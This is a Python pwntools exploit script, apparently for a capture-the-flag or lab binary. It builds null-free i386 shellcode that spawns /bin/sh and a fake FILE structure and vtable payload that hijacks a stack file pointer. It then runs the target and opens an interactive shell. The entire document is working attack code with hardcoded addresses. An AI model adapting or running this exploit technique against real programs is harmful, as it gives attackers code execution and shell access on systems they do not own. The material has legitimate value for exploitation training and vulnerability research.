#!/usr/bin/env python3
from pwn import *
import sys

# Configuration
context.arch = 'i386'
context.log_level = 'info'

def create_null_free_shellcode():
    """Create null-free shellcode that executes /bin/sh"""
    shellcode = asm('''
        /* execve(path='/bin///sh', argv=['sh'], envp=0) */
        /* push '/bin///sh\x00' */
        push 0x68
        push 0x732f2f2f
        push 0x6e69622f
        mov ebx, esp
        /* push argument array ['sh\x00'] */
        /* push 'sh\x00\x00' */
        push 0x1010101
        xor dword ptr [esp], 0x1016972
        xor ecx, ecx
        push ecx /* null terminate */
        push 4
        pop ecx
        add ecx, esp
        push ecx /* 'sh\x00' */
        mov ecx, esp
        xor edx, edx
        /* call execve() */
        push 0x4b /* 0xb */
        pop eax
        xor eax, 0x40
        int 0x80
    ''')
    return shellcode

def generate_payload():
    """Generate and print the payload to stdout"""

    # Create null-free shellcode
    shellcode = create_null_free_shellcode()

    # Buffer address from previous analysis
    buffer_addr = 0xffd6f578

    # Use a common argv[1] address for shellcode location
    argv1_addr = 0xffd6ffb2

    # Build FILE structure hijack payload
    # Create fake FILE structure
    fake_file = cyclic(cyclic_find(0x61616173))  # Pad to vtable pointer offset
    fake_file += p32(buffer_addr)  # vtable pointer
    fake_file += b'Z'*(0x100-len(fake_file))
    # Create fake vtable with shellcode address
    fake_vtable = p32(buffer_addr+0x100)  # ESI Point to shellcode in argv[1]
    fake_vtable += b'@@@@' + b'B' * 0x44# Pad to __xsputn function pointer
    fake_vtable += p32(0xdeadbeef)
    fake_vtable += p32(0xdeadbeee)

    # Complete payload
    payload = fake_file + fake_vtable
    payload += cyclic(cyclic_find(0x61616173))  # Pad to st.fp offset
    payload += p32(buffer_addr)  # Overwrite st.fp with fake FILE addr

    return payload, shellcode

gs = '''
b *0x804cd3c
'''
TARGET = './/////////////target'
payload, shellcode = generate_payload()
args = [TARGET, shellcode]

if '-d' in sys.argv: 
    p = gdb.debug(args, env={}, gdbscript=gs)
else: 
    p = process(args, env={})

print(f"[*] Sending {len(payload)} bytes")
p.sendline(payload)
p.interactive()
